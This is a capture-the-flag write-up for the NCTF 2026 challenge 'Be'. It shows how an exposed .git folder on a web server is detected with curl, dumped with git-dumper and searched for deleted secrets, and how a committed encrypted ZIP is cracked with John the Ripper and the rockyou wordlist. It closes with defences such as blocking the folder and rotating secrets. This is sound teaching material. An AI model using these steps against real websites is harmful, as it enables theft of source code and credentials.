---
title: "NCTF 2026: Be (exposed .git repository)"
description: "A .git folder left in production: the whole history, deleted secrets included, can be downloaded."
date: 2026-11-30 09:40:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web, forensics]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web / Forensics |
| **Flag** | `NCTF{...}` (per-instance) |
| **Solved By** | **5KY11D01** |

---

![Be: overview](/assets/img/posts/nctf/nctf-be-git-exposed-01-brief.svg){: .shadow .rounded-10 }


### Be write-up

The prompt talks about an "abandoned git repository". When a developer deploys a site with a `git clone` or `git pull` in the web directory **without removing the `.git/`**, the whole code history becomes downloadable. And history often holds secrets that were deleted "later" but are still present in the old commits.

#### Reconnaissance

```bash
curl -s -o /dev/null -w "%{http_code}\n" https://<instance>/.git/HEAD
```

A `200` code (and a body like `ref: refs/heads/...`) confirms that `.git/` is exposed.

#### Exploitation

1. **Pull the whole repository** with `git-dumper` (it rebuilds the `.git` even without directory listing):

   ```bash
   pip install git-dumper
   git-dumper https://<instance>/.git/ ./dump
   cd dump
   ```

2. **Explore the history** (the flag is rarely in the last commit):

   ```bash
   git log --oneline --all
   git log -p --all | grep -i -A3 -B3 "flag\|password\|secret\|zip"
   ```

3. You often find an **encrypted ZIP** committed by mistake. Recover the file from the version that contains it:

   ```bash
   git checkout <commit> -- secret.zip
   ```

4. **Crack the ZIP password** with John the Ripper and rockyou:

   ```bash
   zip2john secret.zip > zip.hash
   john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
   john --show zip.hash          # shows the recovered password
   unzip secret.zip              # enter the password
   ```

   (Alternative: `fcrackzip -u -D -p /usr/share/wordlists/rockyou.txt secret.zip`.)

5. The flag is in the extracted file.

#### The logic behind the challenge

This challenge teaches two pentest reflexes. First, **a website is not only its pages**: "hidden" files (`.git`, `.env`, `.svn`, `.bak` backups) are often served by mistake and hold gold. Second, **git forgets nothing**: deleting a secret in a new commit does not erase it from the history. The player learns to "travel back in time" inside a repository and to understand that weak encryption (a ZIP with a dictionary password) protects nothing against a modern dictionary attack.

#### How to defend against it

**Never** deploy the `.git/` to production (deploy an *export* of the code, or block access to the folder on the server side: `location ~ /\.git { deny all; }` under nginx). Purge already-committed secrets with `git filter-repo`, and treat those secrets as **compromised** (rotate and revoke them). Finally, do not rely on ZIP encryption: use a real secret vault and high-entropy passwords.


![Be: exploit run](/assets/img/posts/nctf/nctf-be-git-exposed-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
